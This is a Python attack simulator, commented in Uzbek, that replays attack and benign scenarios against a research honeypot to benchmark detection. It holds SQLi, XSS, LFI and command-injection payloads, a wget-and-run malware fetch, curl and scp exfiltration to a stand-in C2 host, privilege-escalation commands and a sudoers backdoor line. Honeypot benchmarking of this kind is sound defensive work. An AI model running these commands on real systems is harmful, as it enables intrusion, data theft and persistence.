"""
simulator/attack_generator.py — hujum simulyatori va benchmark ma'lumot generatori.

Asosiy g'oya (ilmiy dizayn):
  * Bir xil ssenariylar ketma-ketligi IKKALA honeypot'ga yuboriladi (juftlangan tajriba, seed bilan).
  * Har bir ssenariyning haqiqiy turi (hujum/zararsiz) `sim_runs` jadvaliga yoziladi (ground truth).
  * Hujumchi honeypot javoblariga qarab harakat qiladi: "aniqlash testlari"dan o'tmasa — chiqib ketadi.
    Shuning uchun natijalar oldindan yozib qo'yilmagan — ular honeypot'ning haqiqiy xatti-harakatidan kelib chiqadi.

4 bosqichli hujum (APT kampaniyasi):
  1) Brute Force (SSH)   2) SQLi / XSS (Web)   3) Privilege Escalation (sudo/SUID)   4) Canary o'g'irlash

Ikki rejim:
  run_benchmark()  — offline, tarmoqsiz, virtual vaqt (himoya paytida internet/server shart emas)
  run_live()       — ishlab turgan SSH (asyncssh) va Web (HTTP) serverlarga haqiqiy ulanishlar
"""
import asyncio
import random
import socket
import time
import uuid
from dataclasses import dataclass

import config
from core.database import get_db
from core.engine import HoneypotEngine, VirtualClock
from core.web_honeypot import WebPortal

BROWSER_UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) "
              "Chrome/131.0 Safari/537.36")
ATTACK_UAS = [BROWSER_UA, "sqlmap/1.8.11#stable (https://sqlmap.org)", "python-requests/2.32.3",
              "Mozilla/5.00 (Nikto/2.5.0)"]
WORDLIST_USERS = ["root", "admin", "ubuntu", "oracle", "test", "pi", "user"]
WORDLIST_PASSWORDS = ["123456", "password", "qwerty", "12345678", "P@ssw0rd", "letmein", "root123",
                      "1q2w3e4r", "welcome1", "changeme", "Passw0rd!", "dragon", "111111", "abc123"]
C2_HOST = "203.0.113.50"          # hujjatlar uchun ajratilgan (haqiqiy bo'lmagan) IP
MALWARE_URL = "http://198.51.100.23/bins/x86_64"


# ==========================================================================
#  Mijozlar: offline (in-process) va jonli (tarmoq orqali)
# ==========================================================================
class InProcessClient:
    """Tarmoqsiz: dvigatelni to'g'ridan-to'g'ri chaqiradi, vaqt virtual."""

    def __init__(self, engine, portal, clock, ip, rng):
        self.engine, self.portal, self.clock, self.ip, self.rng = engine, portal, clock, ip, rng
        self.ssh = None
        self.sid = None
        self.actions = 0

    def think(self, lo=0.8, hi=4.0):
        self.clock.advance(self.rng.uniform(lo, hi))

    def ssh_login(self, user, password):
        self.actions += 1
        s = self.engine.open_session("ssh", self.ip, "SSH-2.0-OpenSSH_9.6")
        self.clock.advance(self.rng.uniform(0.2, 0.6))
        if self.engine.authenticate(s, user, password):
            self.ssh = s
            return True
        self.engine.close_session(s)
        return False

    def ssh_exec(self, cmd):
        self.actions += 1
        self.think(0.5, 3.0)
        return self.engine.run_command(self.ssh, cmd).output

    def ssh_close(self):
        if self.ssh is not None:
            self.engine.close_session(self.ssh)
            self.ssh = None

    def web(self, method, path, params=None, data=None, ua=BROWSER_UA):
        self.actions += 1
        self.think(0.3, 2.0)
        headers = {"user-agent": ua}
        for _ in range(3):                                   # 302 yo'naltirishlarga ergashamiz
            s, self.sid = self.portal.get_session(self.sid, self.ip, ua)
            status, _ctype, body, extra = self.portal.handle(s, method, path, dict(params or {}),
                                                             dict(data or {}), "", headers)
            if status == 302 and "Location" in extra:
                method, path, params, data = "GET", extra["Location"], None, None
                continue
            return status, body
        return status, body

    def close(self):
        self.ssh_close()


class LiveClient:
    """Haqiqiy tarmoq: asyncssh (SSH) va requests (HTTP)."""

    def __init__(self, mode, rng, host="127.0.0.1"):
        import requests
        self.host, self.rng = host, rng
        self.ports = config.ports_for(mode)
        self.loop = asyncio.new_event_loop()
        self.http = requests.Session()
        self.conn = None
        self.actions = 0

    def _run(self, coro, timeout=20):
        return self.loop.run_until_complete(asyncio.wait_for(coro, timeout))

    def think(self, lo=0.8, hi=4.0):
        time.sleep(self.rng.uniform(0.01, 0.05))              # jonli rejimda vaqt siqilgan

    def ssh_login(self, user, password):
        import asyncssh
        self.actions += 1
        try:
            self.conn = self._run(asyncssh.connect(
                self.host, self.ports["ssh"], username=user, password=password, known_hosts=None,
                client_keys=None, agent_path=None, preferred_auth="password",
                client_version="OpenSSH_9.6"))
            return True
        except Exception:
            self.conn = None
            return False

    def ssh_exec(self, cmd):
        self.actions += 1
        self.think()
        if self.conn is None:
            return ""
        try:
            r = self._run(self.conn.run(cmd, check=False))
            return (r.stdout or "") + (r.stderr or "")
        except Exception:
            return ""

    def ssh_close(self):
        if self.conn is not None:
            try:
                self.conn.close()
                self._run(self.conn.wait_closed(), 5)
            except Exception:
                pass
            self.conn = None

    def web(self, method, path, params=None, data=None, ua=BROWSER_UA):
        self.actions += 1
        self.think()
        try:
            r = self.http.request(method, f"http://{self.host}:{self.ports['web']}{path}", params=params,
                                  data=data, headers={"User-Agent": ua}, timeout=10)
            return r.status_code, r.text
        except Exception:
            return 0, ""

    def close(self):
        self.ssh_close()
        self.http.close()
        self.loop.close()


# ==========================================================================
#  Hujumchining "bu honeypot emasmi?" testlari (fingerprinting)
# ==========================================================================
def _chk_state(c, rng, user):
    return c.ssh_exec("cd /tmp && pwd").strip() == "/tmp"


def _chk_write_read(c, rng, user):
    tok = "chk" + str(rng.randint(10000, 99999))
    return c.ssh_exec(f"echo {tok} > /tmp/.{tok}; cat /tmp/.{tok}").strip() == tok


def _chk_os(c, rng, user):
    return "22.04" in c.ssh_exec("cat /etc/os-release")


def _chk_binary(c, rng, user):
    return c.ssh_exec("which python3").strip().startswith("/usr/bin/python3")


def _chk_identity(c, rng, user):
    return c.ssh_exec("whoami").strip() == user


def _chk_kernel(c, rng, user):
    return "Ubuntu" in c.ssh_exec("uname -a")


# Tajribali hujumchilarning qo'shimcha testlari — emulyator ularga ATAYLAB moslashtirilmagan
# (aks holda natija o'z-o'zini tasdiqlovchi bo'lib qolardi).
def _chk_packages(c, rng, user):
    out = c.ssh_exec("dpkg -l | wc -l").strip()
    return out.isdigit() and int(out) > 300            # haqiqiy serverda 500+ paket


def _chk_proc_uptime(c, rng, user):
    out = c.ssh_exec("cat /proc/uptime").split()
    return bool(out) and out[0].replace(".", "", 1).isdigit()


def _chk_process_count(c, rng, user):
    out = c.ssh_exec("ls /proc | wc -l").strip()
    return out.isdigit() and int(out) > 50


FINGERPRINT_CHECKS = [_chk_state, _chk_write_read, _chk_os, _chk_binary, _chk_identity, _chk_kernel,
                      _chk_packages, _chk_proc_uptime, _chk_process_count]


def fingerprint(c, rng, user):
    """0–3 ta tasodifiy test. Birortasi o'tmasa -> hujumchi honeypot'ni sezdi."""
    k = rng.choices([0, 1, 2, 3], weights=[25, 30, 30, 15])[0]
    for check in rng.sample(FINGERPRINT_CHECKS, k):
        if not check(c, rng, user):
            return False, check.__name__.replace("_chk_", "")
    return True, None


@dataclass
class Outcome:
    stages_total: int
    stages_completed: int = 0
    detected_honeypot: bool = False
    abort_reason: str = None


def _wrong_passwords(rng, user, n):
    bad = [p for p in WORDLIST_PASSWORDS if (user, p) not in config.ACCEPTED_CREDENTIALS]
    return rng.sample(bad, min(n, len(bad)))


# ==========================================================================
#  Hujum ssenariylari
# ==========================================================================
def sc_apt_campaign(c, rng):
    """4 bosqichli to'liq kampaniya: Brute Force -> SQLi/XSS -> PrivEsc -> Canary o'g'irlash."""
    o = Outcome(stages_total=4)
    # 1) Brute force
    for pw in _wrong_passwords(rng, "admin", rng.randint(3, 6)):
        c.ssh_login("admin", pw)
        c.think(0.3, 1.2)
    if not c.ssh_login("admin", "admin123"):
        o.abort_reason = "login_failed"
        return o
    o.stages_completed = 1
    ok, failed = fingerprint(c, rng, "admin")
    if not ok:
        o.detected_honeypot, o.abort_reason = True, f"fingerprint:{failed}"
        return o
    # 2) Web: SQLi + XSS
    ua = rng.choice(ATTACK_UAS)
    status, body = c.web("GET", "/track", {"id": rng.choice(["1' OR '1'='1", "1' AnD 1=1-- -",
                                                            "NX-1 UNION/**/SELECT user,pass FROM staff--"])}, ua=ua)
    c.web("GET", "/search", {"q": rng.choice(["<script>alert(document.cookie)</script>",
                                             "<svg/onload=alert(1)>"])}, ua=ua)
    status, body = c.web("POST", "/login", data={"username": "admin'-- -", "password": "x"}, ua=ua)
    portal_access = "Operations portal" in body
    o.stages_completed = 2
    # 3) Privilege escalation
    c.ssh_exec("sudo -l")
    c.ssh_exec("find / -perm -4000 -type f 2>/dev/null")
    c.ssh_exec("sudo find . -exec /bin/sh \\; -quit")
    if c.ssh_exec("whoami").strip() == "root":
        o.stages_completed = 3
        c.ssh_exec("cat /etc/shadow")
    # 4) Canary o'g'irlash
    c.ssh_exec("ls -la /srv/backup")
    loot = c.ssh_exec("cat /srv/backup/prod_db_credentials.env")
    c.ssh_exec("tar czf /tmp/.b.tgz /srv/backup")
    c.ssh_exec(f"curl -F file=@/tmp/.b.tgz http://{C2_HOST}/upload")
    if portal_access:
        c.web("GET", "/backup", ua=ua)
        status, body = c.web("GET", "/backup/download", {"file": "salary_2026.xlsx"}, ua=ua)
        loot += body
    if "DB_PASSWORD" in loot or "salary" in loot:
        o.stages_completed = 4
    c.ssh_exec("history -c")
    return o


def sc_ssh_bruteforce(c, rng):
    """Bot: parol tanlash, kirsa — zararli dastur yuklash (Mirai uslubida)."""
    o = Outcome(stages_total=2)
    user = rng.choice(["root", "ubuntu", "oracle", "test", "pi"])
    for pw in _wrong_passwords(rng, user, rng.randint(4, 9)):
        c.ssh_login(user, pw)
        c.think(0.2, 0.8)
    o.stages_completed = 1
    if rng.random() < 0.5:
        user, pw = rng.choice([("root", "root"), ("root", "123456"), ("ubuntu", "ubuntu")])
        if c.ssh_login(user, pw):
            c.ssh_exec("uname -a")
            c.ssh_exec("cat /proc/cpuinfo | grep name | head -n 1")
            out = c.ssh_exec(f"cd /tmp && wget {MALWARE_URL} -O .x && chmod +x .x && ./.x")
            if "saved" in out:
                o.stages_completed = 2
    return o


def sc_web_sqli(c, rng):
    o = Outcome(stages_total=1)
    ua = rng.choice(ATTACK_UAS)
    payloads = ["1' OR '1'='1", "1' oR 1=1-- -", "NX-1 UNION/**/SELECT username,password FROM users--",
                "1 AND SLEEP(5)", "1' AND 1=CONVERT(int,(SELECT @@version))--", "1;DROP TABLE shipments"]
    for p in rng.sample(payloads, rng.randint(1, 3)):
        status, body = c.web("GET", "/track", {"id": p}, ua=ua)
        if "SQL syntax" in body:
            o.stages_completed = 1
    return o


def sc_web_xss(c, rng):
    o = Outcome(stages_total=1)
    payloads = ["<script>alert(1)</script>", "<svg/onload=alert(document.domain)>",
                "<img src=x onerror&#61;alert(1)>", "\"><ScRiPt>fetch('//203.0.113.50/'+document.cookie)</ScRiPt>"]
    for p in rng.sample(payloads, rng.randint(1, 2)):
        c.web("GET", "/search", {"q": p})
    o.stages_completed = 1
    return o


def sc_web_lfi(c, rng):
    o = Outcome(stages_total=1)
    payloads = ["../../../../etc/passwd", "..%2f..%2f..%2fetc%2fpasswd", "....//....//etc/passwd",
                "php://filter/convert.base64-encode/resource=index.php", "/etc/passwd%00.pdf"]
    for p in rng.sample(payloads, rng.randint(1, 2)):
        status, body = c.web("GET", "/backup/download", {"file": p})
        if "root:x:0:0" in body:
            o.stages_completed = 1
    return o


def sc_web_rce(c, rng):
    o = Outcome(stages_total=1)
    payloads = ["127.0.0.1;id", "127.0.0.1 | whoami", "$(uname -a)", "127.0.0.1${IFS}&&${IFS}id",
                "`cat /etc/passwd`"]
    for p in rng.sample(payloads, rng.randint(1, 2)):
        status, body = c.web("GET", "/api/ping", {"host": p}, ua=rng.choice(ATTACK_UAS))
        if "uid=" in body or "www-data" in body or "Linux" in body:
            o.stages_completed = 1
    return o


def sc_insider_canary(c, rng):
    """Ichki tahdid: haqiqiy parol bilan kirib, maxfiy fayllarni qidiradi va olib chiqadi."""
    o = Outcome(stages_total=2)
    if not c.ssh_login("admin", "admin123"):
        return o
    ok, failed = fingerprint(c, rng, "admin")
    if not ok:
        o.detected_honeypot, o.abort_reason = True, f"fingerprint:{failed}"
        return o
    found = c.ssh_exec("find / -name '*.env' 2>/dev/null")
    c.ssh_exec("grep -ri password /home/admin")
    o.stages_completed = 1
    loot = c.ssh_exec("cat /home/admin/prod_db_credentials.env")
    c.ssh_exec(f"scp /home/admin/prod_db_credentials.env backup@{C2_HOST}:/tmp/")
    if "DB_PASSWORD" in loot and ".env" in found:
        o.stages_completed = 2
    return o


def sc_privesc(c, rng):
    o = Outcome(stages_total=2)
    if not c.ssh_login("admin", "admin"):
        return o
    o.stages_completed = 1
    ok, failed = fingerprint(c, rng, "admin")
    if not ok:
        o.detected_honeypot, o.abort_reason = True, f"fingerprint:{failed}"
        return o
    c.ssh_exec("id")
    c.ssh_exec("sudo -l")
    c.ssh_exec("chmod u+s /bin/bash")
    c.ssh_exec(rng.choice(["sudo vim -c ':!/bin/sh'", "sudo find /etc -exec /bin/bash \\;"]))
    if c.ssh_exec("id").startswith("uid=0"):
        o.stages_completed = 2
        c.ssh_exec("echo 'admin ALL=(ALL) NOPASSWD:ALL' >> /etc/sudoers")
    return o


# ==========================================================================
#  Zararsiz (benign) ssenariylar — FPR ni o'lchash uchun
# ==========================================================================
def sc_benign_admin(c, rng):
    """Haqiqiy xodim: ba'zan parolni bir marta xato yozadi, keyin oddiy ishlarni bajaradi."""
    o = Outcome(stages_total=1)
    if rng.random() < 0.4:
        c.ssh_login("deploy", "Deploy@2025")
    if not c.ssh_login("deploy", "Deploy@2026"):
        return o
    for cmd in rng.sample(["uptime", "df -h", "free -h", "docker ps", "systemctl status nginx",
                           "tail -n 20 /var/log/nginx/access.log", "ls -la", "cd app && ls"], 4):
        c.ssh_exec(cmd)
    c.ssh_exec("exit")
    o.stages_completed = 1
    return o


def sc_benign_web(c, rng):
    o = Outcome(stages_total=1)
    c.web("GET", "/")
    c.web("GET", "/track", {"id": f"NX-2026-{rng.randint(10000, 99999)}"})
    c.web("GET", "/search", {"q": rng.choice(["cold storage tashkent", "rates & tariffs",
                                              "container 40ft", "O'Reilly logistics"])})
    if rng.random() < 0.3:
        c.web("POST", "/login", data={"username": "j.karimova", "password": "Spring2026"})
    o.stages_completed = 1
    return o


def sc_benign_monitor(c, rng):
    o = Outcome(stages_total=1)
    for _ in range(3):
        c.web("GET", "/health", ua="kube-probe/1.29")
    o.stages_completed = 1
    return o


def sc_benign_developer(c, rng):
    """Dasturchi SQL bo'yicha maqola qidiradi — kontekstli klassifikator uchun tuzoq (FP xavfi)."""
    o = Outcome(stages_total=1)
    c.web("GET", "/search", {"q": "union select statement tutorial"})
    o.stages_completed = 1
    return o


# (funksiya, hujummi, interaktivmi, canary bosqichi bormi, og'irlik)
SCENARIOS = {
    "apt_campaign_4stage": (sc_apt_campaign, True, True, True, 14),
    "ssh_bruteforce_bot": (sc_ssh_bruteforce, True, False, False, 14),
    "web_sqli": (sc_web_sqli, True, False, False, 9),
    "web_xss": (sc_web_xss, True, False, False, 6),
    "web_lfi": (sc_web_lfi, True, False, False, 6),
    "web_rce": (sc_web_rce, True, False, False, 6),
    "insider_canary_theft": (sc_insider_canary, True, True, True, 8),
    "privesc_sudo_suid": (sc_privesc, True, True, False, 7),
    "benign_admin": (sc_benign_admin, False, True, False, 12),
    "benign_web_visitor": (sc_benign_web, False, False, False, 12),
    "benign_health_monitor": (sc_benign_monitor, False, False, False, 4),
    "benign_developer_search": (sc_benign_developer, False, False, False, 2),
}


def _plan(runs, seed):
    rng = random.Random(seed)
    names = list(SCENARIOS)
    weights = [SCENARIOS[n][4] for n in names]
    return rng.choices(names, weights=weights, k=runs)


def _ip_for(i, name, seed):
    r = random.Random(f"{seed}-{i}")
    if name.startswith("benign"):
        return f"10.20.{r.randint(1, 9)}.{r.randint(2, 250)}"
    return f"{r.choice(['203.0.113', '198.51.100', '192.0.2'])}.{r.randint(2, 254)}"


def _record(db, batch, source, mode, name, start, end, ip, actions, o):
    _f, is_attack, interactive, canary, _w = SCENARIOS[name]
    db.add_sim_run({"batch_id": batch, "source": source, "honeypot_mode": mode, "scenario": name,
                    "is_attack": is_attack, "has_canary_stage": canary, "interactive": interactive,
                    "src_ip": ip, "start_ts": start, "end_ts": end, "stages_total": o.stages_total,
                    "stages_completed": o.stages_completed, "actions": actions,
                    "attacker_detected_honeypot": o.detected_honeypot, "abort_reason": o.abort_reason})


# ==========================================================================
#  Offline benchmark (himoya uchun) — virtual vaqt, tarmoqsiz
# ==========================================================================
def run_benchmark(runs=300, seed=42, days=1.0, progress=None, replace=False):
    """Har bir rejim uchun `runs` ta ssenariy. Juftlangan dizayn: ikkala rejimga aynan bir xil reja.

    replace=True — avvalgi benchmark yozuvlari o'chiriladi (dashboard tugmasi qayta bosilganda
    natijalar ikki marta hisoblanib, n va p-qiymatlar sun'iy o'zgarmasligi uchun).
    """
    db = get_db()
    if replace:
        db.delete_source("benchmark")
    batch = f"bench-{uuid.uuid4().hex[:8]}"
    plan = _plan(runs, seed)
    start_time = time.time() - days * 86400
    gap = days * 86400 / max(runs, 1)
    total = runs * len(config.MODES)
    done = 0
    for mode in config.MODES:
        clock = VirtualClock(start_time)
        engine = HoneypotEngine(mode, source="benchmark", db=db, clock=clock, use_llm=False)
        portal = WebPortal(engine)
        for i, name in enumerate(plan):
            rng = random.Random(f"{seed}-{i}-{name}")         # har ikki rejimda bir xil hujumchi
            ip = _ip_for(i, name, seed)
            client = InProcessClient(engine, portal, clock, ip, rng)
            t_start = clock.now()
            outcome = SCENARIOS[name][0](client, rng)
            client.close()
            clock.advance(0.5)
            _record(db, batch, "benchmark", mode, name, t_start, clock.now(), ip, client.actions, outcome)
            clock.advance(gap * random.Random(i).uniform(0.5, 1.5))
            done += 1
            if progress:
                progress(done / total)
    return batch


# ==========================================================================
#  Jonli simulyatsiya — ishlab turgan serverlarga
# ==========================================================================
def port_open(port, host="127.0.0.1"):
    try:
        with socket.create_connection((host, port), timeout=1):
            return True
    except OSError:
        return False


def servers_status():
    return {f"{mode}:{proto}": port_open(port)
            for mode in config.MODES for proto, port in config.ports_for(mode).items()}


def run_live(runs=10, seed=None, progress=None):
    """Har bir rejim uchun `runs` ta ssenariyni tarmoq orqali yuboradi (ketma-ket)."""
    if not all(servers_status().values()):
        raise RuntimeError("Honeypot serverlari ishlamayapti: avval `python main.py run` ni ishga tushiring.")
    db = get_db()
    seed = seed if seed is not None else random.randint(1, 10**6)
    batch = f"live-{uuid.uuid4().hex[:8]}"
    plan = _plan(runs, seed)
    total = runs * len(config.MODES)
    done = 0
    for mode in config.MODES:
        for i, name in enumerate(plan):
            rng = random.Random(f"{seed}-{i}-{name}")
            client = LiveClient(mode, rng)
            t_start = time.time()
            try:
                outcome = SCENARIOS[name][0](client, rng)
            finally:
                client.close()
            time.sleep(0.3)                       # server sessiyani yopib, yozib ulgursin
            _record(db, batch, "live", mode, name, t_start, time.time(), "127.0.0.1",
                    client.actions, outcome)
            time.sleep(0.05)
            done += 1
            if progress:
                progress(done / total)
    return batch
